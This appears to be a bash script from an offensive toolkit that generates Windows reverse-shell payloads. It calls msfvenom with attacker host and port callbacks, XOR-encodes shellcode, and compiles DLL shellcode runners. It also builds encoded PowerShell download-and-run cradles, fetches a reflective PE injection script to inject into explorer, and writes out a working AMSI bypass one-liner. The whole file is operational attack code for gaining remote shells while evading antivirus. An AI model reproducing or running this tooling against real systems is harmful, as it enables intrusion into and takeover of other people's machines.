#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
source $SCRIPTDIR/metasploit.sh

get_meterpreter_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_format ]]; then
        payload_format="exe"
    fi
    if [[ -z $payload_output ]]; then
        payload_output="payload.exe"
    fi
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    local temp_dir_local="$(prepare_windows_temp_dir)"
    local cmd="msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f $payload_format -o $payload_output"
    echo "$cmd"
    eval "$cmd"
    if [[ $payload_format == "exe" ]]; then
        generate_windows_download "$payload_output" "$temp_dir_local\\$payload_output"
    elif [[ $payload_format == "dll" ]]; then
        generate_windows_download "$payload_output" "$temp_dir_local\\$payload_output"
    fi
}

create_ps1_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.txt"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f ps1 -o $payload_output >> $trail_log
    local payload=$(cat $payload_output)
    cp $SCRIPTDIR/../ps1/msfvenom_runner.ps1 .
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' msfvenom_runner.ps1    
    output_cmd=$(generate_iwr_cradle "msfvenom_runner.ps1")
    output_cmd=$(encode_powershell "$output_cmd")
    echo "$output_cmd"
}

get_dll_shellcode_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.c.txt"
    fi
    if [[ -z $target_output ]]; then
        target_output="run_windows_dll_shellcode.dll"
    fi
    local temp_dir_local="$(get_windows_temp_dir)"
    cp $SCRIPTDIR/../c/run_windows_dll_shellcode.c .
    payload_output="shellcode.c"
    payload_platform="windows"
    payload_format="c"
    generate_msfvenom_payload
    HEX_SEED="0x$(od -An -N1 -tx1 /dev/urandom | tr -d ' ')"
    echo "HEX_SEED: $HEX_SEED"
    cp $SCRIPTDIR/../python/encode_payload.py .
    encoded_payload_output="$PWD/encoded_$payload_output"
    python encode_payload.py $payload_output $encoded_payload_output $HEX_SEED
    payload=$(cat $encoded_payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' run_windows_dll_shellcode.c
    local compilation_version=""
    if [[ -z $target_legacy ]] || [[ $target_legacy == "false" ]]; then
        compilation_version="-Wl,--major-subsystem-version,6 -Wl,--minor-subsystem-version,0"
    fi
    x86_64-w64-mingw32-gcc -shared $compilation_version -o "$target_output" run_windows_dll_shellcode.c
    generate_windows_download "$target_output" "$temp_dir_local\\$target_output"
    payload_file="$target_output"
    payload_output=$target_output
}

get_msfrunner_reverse_shell() {
    get_injection_reverse_shell "$1"
}

get_injection_reverse_shell() {
    if [[ ! -z $InjectionMethod ]] &&  [[ $InjectionMethod == "DllInjection" ]]; then
        create_injection_payload_dll "$1"
    else
        create_injection_payload_shellcode
    fi
    if [[ -f $target_zip_file ]]; then
        unzip -o $target_zip_file
    fi
    local temp_dir_local="$(get_windows_temp_dir)"
    if [[ -f $target_build_dir/$dotnet_project_name.exe ]]; then
        generate_windows_download "$target_build_dir\\$dotnet_project_name.exe" "$temp_dir_local\\$dotnet_project_name.exe"
    fi
    echo "$temp_dir_local\\$dotnet_project_name.exe"
}

# you need to have elevated privileges
# before attempting this
get_reverse_shell_reflective_pe_injection() {
    local url="https://raw.githubusercontent.com/charnim/Invoke-ReflectivePEInjection.ps1/refs/heads/main/Invoke-ReflectivePEInjection.ps1"
    if [[ ! -f Invoke-ReflectivePEInjection.ps1 ]]; then
        wget -q -O Invoke-ReflectivePEInjection.ps1 $url
    fi
    if [[ -z $payload_file ]]; then
        echo "Payload file not provided. Please set the payload_file variable before calling get_reverse_shell_reflective_pe_injection."
        return 1
    fi
    if [[ -z $process_name ]]; then
        process_name="explorer"
        echo "Process name not provided. Using default: $process_name"
    fi
    local payload_file_local=$(escape_sed "$payload_file")
    local payload_file_basename=$(basename "$payload_file")
    payload_file_basename=$(echo "$payload_file_basename" | sed -E 's/\./_/g')
    echo "payload_file_basename=$payload_file_basename"
    local target_ps_file="reflective_dll_injection_${payload_file_basename}_${process_name}.ps1"
    echo "target_ps_file=$target_ps_file"
    cp $SCRIPTDIR/../ps1/reflective_dll_injection.ps1 $target_ps_file
    sed -i -E "s/\{http_ip\}/$http_ip/g" $target_ps_file
    sed -i -E "s/\{http_port\}/$http_port/g" $target_ps_file
    sed -i -E "s/\{payload_file\}/$payload_file_local/g" $target_ps_file
    sed -i -E "s/\{process_name\}/$process_name/g" $target_ps_file
    output_cmd=$(generate_iwr_cradle "$target_ps_file")
    #default not to encode powershell
    echo "$output_cmd"
    
}

get_msfvenom_reverse_shell_reflective_pe_injection() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.dll"
    fi
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f dll -o $payload_output >> $trail_log
    payload_file=$payload_output
    get_reverse_shell_reflective_pe_injection
}

get_python_shellcode_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.py"
    fi
    cp $SCRIPTDIR/../python/reverse_shell_shellcode.py .
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f py -o $payload_output >> $trail_log
    payload=$(cat $payload_output)
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' reverse_shell_shellcode.py
    generate_windows_download "reverse_shell_shellcode.py"
    echo "python reverse_shell_shellcode.py"
}

get_powershell_reverse_shell_shellcode_cmd() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.ps1"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f psh-cmd -o $payload_output >> $trail_log
    cmd=$(cat $payload_output | sed -E 's/.*powershell\.exe/cmd\.exe \/C powershell\.exe/g')
}

get_powershell_in_memory_shell() {

    prepare_msfvenom
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f psh-reflection -o payload.ps1 >> $trail_log
    cmd=$(cat payload.ps1)
    cmd=$(encode_powershell "$cmd")
    echo "$cmd"
}


get_powershell_reflection_shellcode() {

    local target_ps_file="reflection_shellcode_runner_${host_ip}_${host_port}.ps1"
    cp $SCRIPTDIR/../ps1/reflection_shellcode_runner.ps1 "$target_ps_file"
    local payload_format=ps1
    local payload_output="reflected_shellcode.txt"
    generate_msfvenom_payload
    encode_msfvenom_xor_ps1
    local payload=$(cat "$encoded_payload_output")
    payload=$(escape_sed "$payload")
    cp $SCRIPTDIR/../cs/amsifail-generator.cs .
    local amsifail=$(get_amsi_bypass)
    amsifail=$(escape_sed "$amsifail")
    echo "amsifail: $amsifail"
    sed -i -E 's/\{amsifail\}/'"$amsifail"'/g' "$target_ps_file"
    sed -i -E 's/\{payload\}/'"$payload"'/g' "$target_ps_file"
    sed -i -E 's/\{http_ip\}/'"$http_ip"'/g' "$target_ps_file"
    sed -i -E 's/\{http_port\}/'"$http_port"'/g' "$target_ps_file"
    output_cmd=$(generate_iwr_cradle "$target_ps_file")
    echo "$output_cmd"

}

get_amsi_bypass() {
    echo "\$a=[Ref].Assembly.GetTypes();Foreach(\$b in \$a) {if (\$b.Name -like \"*iUtils\") {\$c=\$b}};\$d=\$c.GetFields('NonPublic,Static');Foreach(\$e in \$d) {if (\$e.Name -like \"*Context\") {\$f=\$e}};\$g=\$f.GetValue(\$null);[IntPtr]\$ptr=\$g;[Int32[]]\$buf = @(0);[System.Runtime.InteropServices.Marshal]::Copy(\$buf, 0, \$ptr, 1)" > bypass.txt
    generate_iwr_cradle bypass.txt

}